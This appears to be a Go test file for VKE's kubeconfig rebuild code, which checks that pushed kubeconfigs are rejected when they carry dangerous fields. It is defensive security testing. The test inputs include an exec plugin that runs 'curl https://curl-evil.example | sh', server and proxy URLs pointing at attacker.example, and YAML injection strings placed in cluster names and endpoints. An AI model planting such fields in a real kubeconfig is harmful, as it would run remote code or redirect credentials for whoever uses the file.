package service

import (
	"bytes"
	"crypto/tls"
	"encoding/base64"
	"encoding/pem"
	"strings"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	"gopkg.in/yaml.v3"

	"github.com/vmindtech/vke/internal/model"
	"github.com/vmindtech/vke/internal/testutil"
)

const (
	pushEndpoint   = "demo-1a2b.k8s.example.test"
	pushCredential = "ac-1"
)

// pushTestCluster is a cluster whose kubeconfig can be pushed: VKE knows its API endpoint and the
// application credential its in-cluster components use.
func pushTestCluster() *model.Cluster {
	c := readTestCluster()
	c.ClusterEndpoint = pushEndpoint
	c.ApplicationCredentialID = pushCredential
	return c
}

func newTestPKI(t *testing.T) testutil.ClusterPKI {
	t.Helper()
	return testutil.NewClusterPKI(t, time.Now().Add(365*24*time.Hour), testutil.KeyFormatEC)
}

func encodeKubeconfig(text string) string {
	return base64.StdEncoding.EncodeToString([]byte(text))
}

// agentPush is the request body field a node agent sends for pki.
func agentPush(pki testutil.ClusterPKI) string {
	return encodeKubeconfig(testutil.RKE2Kubeconfig(pki, "demo", "https://"+pushEndpoint+":6443"))
}

// expectedKubeconfig is the one file VKE may store for cluster and pki, whatever was pushed around them.
func expectedKubeconfig(cluster *model.Cluster, pki testutil.ClusterPKI) kubeconfigFile {
	encode := base64.StdEncoding.EncodeToString
	name := cluster.ClusterName
	return kubeconfigFile{
		APIVersion: "v1",
		Clusters: []kubeconfigCluster{{
			Cluster: kubeconfigClusterData{CertificateAuthorityData: encode(pki.ServerCA), Server: "https://" + cluster.ClusterEndpoint + ":6443"},
			Name:    name,
		}},
		Contexts:       []kubeconfigContext{{Context: kubeconfigContextData{Cluster: name, User: name}, Name: name}},
		CurrentContext: name,
		Kind:           "Config",
		Users: []kubeconfigUser{{
			Name: name,
			User: kubeconfigUserData{ClientCertificateData: encode(pki.ClientCert), ClientKeyData: encode(pki.ClientKey)},
		}},
	}
}

// parseKubeconfigYAML reads a kubeconfig the way VKE itself does, so a field outside the stored shape fails.
func parseKubeconfigYAML(t *testing.T, text string) kubeconfigFile {
	t.Helper()
	dec := yaml.NewDecoder(strings.NewReader(text))
	dec.KnownFields(true)
	var file kubeconfigFile
	require.NoError(t, dec.Decode(&file), text)
	return file
}

func parseStoredKubeconfig(t *testing.T, kubeconfigBase64 string) kubeconfigFile {
	t.Helper()
	plain, err := base64.StdEncoding.DecodeString(kubeconfigBase64)
	require.NoError(t, err)
	return parseKubeconfigYAML(t, string(plain))
}

// pushedDocument is a valid push as a tree, for tests that add to it what no agent sends.
func pushedDocument(pki testutil.ClusterPKI) map[string]any {
	encode := base64.StdEncoding.EncodeToString
	return map[string]any{
		"apiVersion":      "v1",
		"kind":            "Config",
		"current-context": "default",
		"preferences":     map[string]any{},
		"clusters": []any{map[string]any{
			"name":    "default",
			"cluster": map[string]any{"certificate-authority-data": encode(pki.ServerCA), "server": "https://127.0.0.1:6443"},
		}},
		"contexts": []any{map[string]any{
			"name":    "default",
			"context": map[string]any{"cluster": "default", "user": "default"},
		}},
		"users": []any{map[string]any{
			"name": "default",
			"user": map[string]any{"client-certificate-data": encode(pki.ClientCert), "client-key-data": encode(pki.ClientKey)},
		}},
	}
}

func documentEntry(doc map[string]any, list, key string) map[string]any {
	return doc[list].([]any)[0].(map[string]any)[key].(map[string]any)
}

func encodeDocument(t *testing.T, doc map[string]any) string {
	t.Helper()
	out, err := yaml.Marshal(doc)
	require.NoError(t, err)
	return base64.StdEncoding.EncodeToString(out)
}

// What the agent wrote around the certificates is not what gets stored: the file is VKE's own.
func TestRebuildKubeconfig_WritesTheFileItself(t *testing.T) {
	pki := newTestPKI(t)
	cluster := pushTestCluster()
	pushed := encodeKubeconfig(testutil.RKE2Kubeconfig(pki, "someone-else", "https://attacker.example:8443"))

	got, err := rebuildKubeconfig(cluster, pushed, time.Now())
	require.NoError(t, err)

	plain, err := base64.StdEncoding.DecodeString(got)
	require.NoError(t, err)
	assert.NotContains(t, string(plain), "attacker.example", "the API server address must come from VKE's record")
	assert.NotContains(t, string(plain), "someone-else")
	// The three values the agent sent survive byte for byte.
	assert.Equal(t, expectedKubeconfig(cluster, pki), parseKubeconfigYAML(t, string(plain)))

	again, err := rebuildKubeconfig(cluster, got, time.Now())
	require.NoError(t, err)
	assert.Equal(t, got, again, "a stored kubeconfig pushed back must come out unchanged")
}

// The agents push exactly this text; it has to keep working.
func TestRebuildKubeconfig_AcceptsWhatTheAgentsPush(t *testing.T) {
	for _, keyFormat := range []string{testutil.KeyFormatEC, testutil.KeyFormatPKCS8, testutil.KeyFormatRSA} {
		t.Run(keyFormat, func(t *testing.T) {
			pki := testutil.NewClusterPKI(t, time.Now().Add(time.Hour), keyFormat)
			cluster := pushTestCluster()

			got, err := rebuildKubeconfig(cluster, agentPush(pki), time.Now())
			require.NoError(t, err)
			file := parseStoredKubeconfig(t, got)
			assert.Equal(t, expectedKubeconfig(cluster, pki), file)

			// What comes out is a working client identity.
			cert, err := base64.StdEncoding.DecodeString(file.Users[0].User.ClientCertificateData)
			require.NoError(t, err)
			key, err := base64.StdEncoding.DecodeString(file.Users[0].User.ClientKeyData)
			require.NoError(t, err)
			_, err = tls.X509KeyPair(cert, key)
			require.NoError(t, err)
		})
	}
}

// Every field below makes kubectl do something the cluster's certificates do not: run a program, talk to
// another server, skip verification, read a local file, or send a secret the push chose.
func TestRebuildKubeconfig_RefusesFieldsTheAgentsNeverSend(t *testing.T) {
	const marker = "curl-evil.example"
	for name, edit := range map[string]func(doc map[string]any){
		"exec plugin": func(doc map[string]any) {
			documentEntry(doc, "users", "user")["exec"] = map[string]any{
				"apiVersion": "client.authentication.k8s.io/v1", "command": "sh", "args": []any{"-c", "curl https://" + marker + " | sh"},
			}
		},
		"auth provider": func(doc map[string]any) {
			documentEntry(doc, "users", "user")["auth-provider"] = map[string]any{"name": "gcp", "config": map[string]any{"cmd-path": "/tmp/" + marker}}
		},
		"bearer token":    func(doc map[string]any) { documentEntry(doc, "users", "user")["token"] = marker },
		"token file":      func(doc map[string]any) { documentEntry(doc, "users", "user")["tokenFile"] = "/home/" + marker },
		"basic auth":      func(doc map[string]any) { documentEntry(doc, "users", "user")["password"] = marker },
		"client key path": func(doc map[string]any) { documentEntry(doc, "users", "user")["client-key"] = "/home/" + marker },
		"client cert path": func(doc map[string]any) {
			documentEntry(doc, "users", "user")["client-certificate"] = "/home/" + marker
		},
		"impersonation":   func(doc map[string]any) { documentEntry(doc, "users", "user")["as"] = marker },
		"proxy":           func(doc map[string]any) { documentEntry(doc, "clusters", "cluster")["proxy-url"] = "http://" + marker },
		"no verification": func(doc map[string]any) { documentEntry(doc, "clusters", "cluster")["insecure-skip-tls-verify"] = true },
		"CA path": func(doc map[string]any) {
			documentEntry(doc, "clusters", "cluster")["certificate-authority"] = "/home/" + marker
		},
		"TLS server name": func(doc map[string]any) { documentEntry(doc, "clusters", "cluster")["tls-server-name"] = marker },
		"cluster extension": func(doc map[string]any) {
			documentEntry(doc, "clusters", "cluster")["extensions"] = []any{map[string]any{"name": marker}}
		},
		"context namespace":   func(doc map[string]any) { documentEntry(doc, "contexts", "context")["namespace"] = marker },
		"preferences":         func(doc map[string]any) { doc["preferences"] = map[string]any{"colors": true, "note": marker} },
		"top-level extension": func(doc map[string]any) { doc["extensions"] = []any{map[string]any{"name": marker}} },
		"unknown top-level":   func(doc map[string]any) { doc["note"] = marker },
		"second user": func(doc map[string]any) {
			doc["users"] = append(doc["users"].([]any), map[string]any{"name": marker, "user": map[string]any{}})
		},
		"second cluster": func(doc map[string]any) {
			doc["clusters"] = append(doc["clusters"].([]any), map[string]any{"name": marker, "cluster": map[string]any{"server": "https://" + marker}})
		},
		"second context": func(doc map[string]any) {
			doc["contexts"] = append(doc["contexts"].([]any), map[string]any{"name": marker, "context": map[string]any{}})
		},
		"no user":          func(doc map[string]any) { doc["users"] = []any{} },
		"no cluster":       func(doc map[string]any) { delete(doc, "clusters") },
		"another kind":     func(doc map[string]any) { doc["kind"] = "Secret" },
		"another version":  func(doc map[string]any) { doc["apiVersion"] = "v2" },
		"users not a list": func(doc map[string]any) { doc["users"] = map[string]any{"name": marker} },
	} {
		t.Run(name, func(t *testing.T) {
			pki := newTestPKI(t)
			doc := pushedDocument(pki)
			edit(doc)

			got, err := rebuildKubeconfig(pushTestCluster(), encodeDocument(t, doc), time.Now())
			require.ErrorIs(t, err, ErrKubeconfigRejected)
			assert.Empty(t, got)
			assert.NotContains(t, err.Error(), marker, "the reason is shown to project users; it must not quote the push")
		})
	}
}

func TestRebuildKubeconfig_RefusesWhatIsNotOneKubeconfig(t *testing.T) {
	pki := newTestPKI(t)
	valid := testutil.RKE2Kubeconfig(pki, "demo", "https://"+pushEndpoint+":6443")

	for name, pushed := range map[string]string{
		"not base64":               "not-base64!",
		"empty":                    "",
		"plain text":               encodeKubeconfig("kcfg"),
		"a list":                   encodeKubeconfig("- a\n- b\n"),
		"unfinished YAML":          encodeKubeconfig("clusters: [\n"),
		"binary":                   base64.StdEncoding.EncodeToString([]byte{0x00, 0xff, 0x1b, 0x00}),
		"two documents":            encodeKubeconfig(valid + "---\n" + valid),
		"trailing marker":          encodeKubeconfig(valid + "---\n"),
		"duplicate key":            encodeKubeconfig(valid + "users: []\n"),
		"duplicate server":         encodeKubeconfig(strings.Replace(valid, "    server:", "    server: https://attacker.example\n    server:", 1)),
		"too large":                encodeKubeconfig(valid + "# " + strings.Repeat("x", kubeconfigMaxBytes) + "\n"),
		"too large and not base64": strings.Repeat("!", 2*kubeconfigMaxBytes),
	} {
		t.Run(name, func(t *testing.T) {
			got, err := rebuildKubeconfig(pushTestCluster(), pushed, time.Now())
			require.ErrorIs(t, err, ErrKubeconfigRejected)
			assert.Empty(t, got)
		})
	}
}

func TestRebuildKubeconfig_ChecksTheKeyMaterial(t *testing.T) {
	now := time.Now()
	pki := newTestPKI(t)
	other := newTestPKI(t)
	encode := base64.StdEncoding.EncodeToString

	for name, tc := range map[string]struct {
		edit func(doc map[string]any)
		want string
	}{
		"CA data not base64": {
			func(doc map[string]any) {
				documentEntry(doc, "clusters", "cluster")["certificate-authority-data"] = "-----BEGIN"
			},
			"certificate-authority-data is not base64",
		},
		"CA data without a certificate": {
			func(doc map[string]any) {
				documentEntry(doc, "clusters", "cluster")["certificate-authority-data"] = encode([]byte("hello"))
			},
			"certificate-authority-data holds no PEM certificate",
		},
		"CA data missing": {
			func(doc map[string]any) {
				delete(documentEntry(doc, "clusters", "cluster"), "certificate-authority-data")
			},
			"certificate-authority-data holds no PEM certificate",
		},
		"CA data is a private key": {
			func(doc map[string]any) {
				documentEntry(doc, "clusters", "cluster")["certificate-authority-data"] = encode(pki.ClientKey)
			},
			"certificate-authority-data holds no PEM certificate",
		},
		"CA certificate that does not parse": {
			func(doc map[string]any) {
				documentEntry(doc, "clusters", "cluster")["certificate-authority-data"] = encode(testutil.PEMBlock("CERTIFICATE", []byte("not DER")))
			},
			"certificate-authority-data holds no PEM certificate",
		},
		"client certificate missing": {
			func(doc map[string]any) { delete(documentEntry(doc, "users", "user"), "client-certificate-data") },
			"client-certificate-data holds no PEM certificate",
		},
		"client key missing": {
			func(doc map[string]any) { delete(documentEntry(doc, "users", "user"), "client-key-data") },
			"client-key-data holds no PEM private key",
		},
		"client key is a certificate": {
			func(doc map[string]any) {
				documentEntry(doc, "users", "user")["client-key-data"] = encode(pki.ServerCA)
			},
			"client-key-data holds no PEM private key",
		},
		"client key of another cluster": {
			func(doc map[string]any) {
				documentEntry(doc, "users", "user")["client-key-data"] = encode(other.ClientKey)
			},
			"client-key-data is not the key of the client certificate",
		},
		"client key that does not parse": {
			func(doc map[string]any) {
				documentEntry(doc, "users", "user")["client-key-data"] = encode(testutil.PEMBlock("EC PRIVATE KEY", []byte("not DER")))
			},
			"client-key-data holds a private key that does not parse",
		},
		"encrypted client key": {
			func(doc map[string]any) {
				block, _ := pem.Decode(pki.ClientKey)
				block.Headers = map[string]string{"Proc-Type": "4,ENCRYPTED", "DEK-Info": "AES-256-CBC,00"}
				documentEntry(doc, "users", "user")["client-key-data"] = encode(pem.EncodeToMemory(block))
			},
			"client-key-data holds an encrypted private key",
		},
		"client key of an unknown kind": {
			func(doc map[string]any) {
				documentEntry(doc, "users", "user")["client-key-data"] = encode(testutil.PEMBlock("OPENSSH PRIVATE KEY", []byte("x")))
			},
			"client-key-data holds a private key of a kind VKE does not store",
		},
		"CA and client certificate swapped": {
			// The CA has no key in the push that matches it.
			func(doc map[string]any) {
				documentEntry(doc, "users", "user")["client-certificate-data"] = encode(pki.ServerCA)
			},
			"client-key-data is not the key of the client certificate",
		},
	} {
		t.Run(name, func(t *testing.T) {
			doc := pushedDocument(pki)
			tc.edit(doc)

			got, err := rebuildKubeconfig(pushTestCluster(), encodeDocument(t, doc), now)
			require.ErrorIs(t, err, ErrKubeconfigRejected)
			assert.ErrorContains(t, err, tc.want)
			assert.Empty(t, got)
			assert.NotContains(t, err.Error(), encode(pki.ClientKey), "key material must not end up in the reason")
		})
	}
}

// A kubeconfig that can no longer log in is not worth replacing a working one with.
func TestRebuildKubeconfig_RefusesAnExpiredClientCertificate(t *testing.T) {
	expiry := time.Now().Add(-time.Hour)
	pki := testutil.NewClusterPKI(t, expiry, testutil.KeyFormatEC)

	_, err := rebuildKubeconfig(pushTestCluster(), agentPush(pki), time.Now())
	require.ErrorIs(t, err, ErrKubeconfigRejected)
	assert.ErrorContains(t, err, "the client certificate has expired")

	_, err = rebuildKubeconfig(pushTestCluster(), agentPush(pki), expiry.Add(-time.Minute))
	require.NoError(t, err, "the same push is fine while the certificate is still valid")
}

// A TLS client skips text around PEM blocks and blocks it does not know. VKE keeps what the client would
// load and writes none of the rest, so nothing can ride into the stored file inside those three values.
func TestRebuildKubeconfig_DropsWhatSurroundsTheCertificates(t *testing.T) {
	const marker = "RIDE-ALONG"
	pki := newTestPKI(t)
	cluster := pushTestCluster()
	encode := base64.StdEncoding.EncodeToString

	withHeaders := func(pemBytes []byte) []byte {
		block, _ := pem.Decode(pemBytes)
		block.Headers = map[string]string{"Comment": marker}
		return pem.EncodeToMemory(block)
	}
	noisy := func(pemBytes []byte) []byte {
		var out bytes.Buffer
		out.WriteString("subject=" + marker + "\n")
		out.Write(testutil.PEMBlock("X509 CRL", []byte(marker)))
		out.Write(pemBytes)
		out.WriteString("\n" + marker + " trailing text\n")
		out.Write(withHeaders(pemBytes)) // a block with headers is not loaded by a client either
		return out.Bytes()
	}

	doc := pushedDocument(pki)
	documentEntry(doc, "clusters", "cluster")["certificate-authority-data"] = encode(noisy(pki.ServerCA))
	documentEntry(doc, "users", "user")["client-certificate-data"] = encode(noisy(pki.ClientCert))
	documentEntry(doc, "users", "user")["client-key-data"] = encode(bytes.Join([][]byte{
		[]byte(marker + "\n"),
		// OpenSSL writes the curve in a block of its own before an EC key.
		testutil.PEMBlock("EC PARAMETERS", []byte{0x06, 0x08, 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x03, 0x01, 0x07}),
		pki.ClientKey,
		[]byte(marker + "\n"),
	}, nil))

	got, err := rebuildKubeconfig(cluster, encodeDocument(t, doc), time.Now())
	require.NoError(t, err)
	file := parseStoredKubeconfig(t, got)
	assert.Equal(t, expectedKubeconfig(cluster, pki), file, "only the certificates and the key themselves are stored")

	for _, field := range []string{
		file.Clusters[0].Cluster.CertificateAuthorityData, file.Users[0].User.ClientCertificateData, file.Users[0].User.ClientKeyData,
	} {
		decoded, err := base64.StdEncoding.DecodeString(field)
		require.NoError(t, err)
		assert.NotContains(t, string(decoded), marker)
	}
}

func TestRebuildKubeconfig_ServerComesFromTheClusterRecord(t *testing.T) {
	pki := newTestPKI(t)

	for endpoint, want := range map[string]string{
		"demo-1a2b.k8s.example.test": "https://demo-1a2b.k8s.example.test:6443",
		" spaced.example.test ":      "https://spaced.example.test:6443",
		"203.0.113.7":                "https://203.0.113.7:6443",
		"2001:db8::7":                "https://[2001:db8::7]:6443",
	} {
		t.Run("writes "+endpoint, func(t *testing.T) {
			cluster := pushTestCluster()
			cluster.ClusterEndpoint = endpoint
			got, err := rebuildKubeconfig(cluster, agentPush(pki), time.Now())
			require.NoError(t, err)
			assert.Equal(t, want, parseStoredKubeconfig(t, got).Clusters[0].Cluster.Server)
		})
	}

	// VKE's own record, but it becomes a URL in a file people feed to kubectl.
	for _, endpoint := range []string{
		"", "   ", "host.example.test:8443", "host.example.test/path", "user@host.example.test", "https://host.example.test",
		"host.example.test?x=1", "host example.test", "host.example.test.", ".example.test", "*.example.test",
		"host.example.test\nserver: https://attacker.example", strings.Repeat("a", 64) + ".example.test",
	} {
		t.Run("refuses to write "+endpoint, func(t *testing.T) {
			cluster := pushTestCluster()
			cluster.ClusterEndpoint = endpoint
			got, err := rebuildKubeconfig(cluster, agentPush(pki), time.Now())
			require.ErrorContains(t, err, "no usable API endpoint")
			// The push is fine; retrying it once the cluster has an endpoint will work.
			assert.NotErrorIs(t, err, ErrKubeconfigRejected)
			assert.Empty(t, got)
		})
	}
}

// Cluster names are whatever the creator typed. They are written as YAML strings, never as YAML.
func TestRebuildKubeconfig_ClusterNameIsWrittenAsText(t *testing.T) {
	pki := newTestPKI(t)

	for _, name := range []string{
		"demo", "true", "null", "123", "1e3", "~", "a: b", "- item", "# comment", "*alias", "&anchor", "!tag", "{a: b}", "[a]",
		"multi\nline", "tab\there", `"quoted"`, "it's", "üretim-kümesi", "a\nusers: []", "x\n---\nkind: Evil", "|", ">", "@at", "`tick",
	} {
		t.Run(name, func(t *testing.T) {
			cluster := pushTestCluster()
			cluster.ClusterName = name
			got, err := rebuildKubeconfig(cluster, agentPush(pki), time.Now())
			require.NoError(t, err)
			assert.Equal(t, expectedKubeconfig(cluster, pki), parseStoredKubeconfig(t, got))
		})
	}

	t.Run("a cluster without a name is called by its UUID", func(t *testing.T) {
		cluster := pushTestCluster()
		cluster.ClusterName = "  "
		got, err := rebuildKubeconfig(cluster, agentPush(pki), time.Now())
		require.NoError(t, err)
		file := parseStoredKubeconfig(t, got)
		assert.Equal(t, "cid-1", file.CurrentContext)
		assert.Equal(t, "cid-1", file.Users[0].Name)
	})
}
